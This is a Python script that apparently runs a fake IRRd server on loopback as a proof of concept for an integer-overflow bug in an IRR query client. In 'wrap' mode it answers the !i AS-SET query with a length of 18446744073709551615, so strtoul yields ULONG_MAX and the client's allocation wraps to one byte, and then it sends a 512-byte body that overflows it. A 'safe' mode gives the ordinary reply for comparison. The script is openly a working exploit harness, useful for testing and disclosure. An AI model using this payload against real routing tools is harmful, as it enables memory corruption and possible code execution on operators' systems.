#!/usr/bin/env python3
"""Loopback-only fake IRRd. Replies C to housekeeping queries and gives the
attacker-shaped A<len> reply to the AS-SET expansion query (!i...).

Usage: fake_irrd.py PORT MODE [MARKER]
  MODE=wrap   A18446744073709551615 (strtoul -> ULONG_MAX, malloc wraps to 1)
  MODE=safe   A0 (ordinary empty reply, terminated by C)
Marker is a byte string (any length); the body repeats it to 512 bytes in
wrap mode."""
import socket
import sys
import time

port = int(sys.argv[1])
mode = sys.argv[2]
marker = sys.argv[3].encode() if len(sys.argv) > 3 else b"D"
if not marker:
    raise SystemExit("marker must not be empty")

srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind(("127.0.0.1", port))
srv.listen(1)
conn, addr = srv.accept()
conn.settimeout(15)
buf = b""
queries = []
while True:
    while b"\n" in buf:
        line, buf = buf.split(b"\n", 1)
        queries.append(line + b"\n")
        if line.startswith(b"!i"):
            if mode == "safe":
                head, body = b"A0\n", b""
            else:
                want = 512
                body = (marker * (want // len(marker) + 1))[:want]
                head = b"A18446744073709551615\n"
            print("ATTACK_REPLY=" + repr(head + body[:64]), flush=True)
            conn.sendall(head + body)
            if mode == "safe":
                conn.sendall(b"C\n")
            time.sleep(3)
            conn.close()
            srv.close()
            print("QUERIES=" + repr(queries), flush=True)
            raise SystemExit(0)
        conn.sendall(b"C\n")
    try:
        chunk = conn.recv(4096)
    except socket.timeout:
        break
    if not chunk:
        break
    buf += chunk
conn.close()
srv.close()
print("QUERIES=" + repr(queries), flush=True)
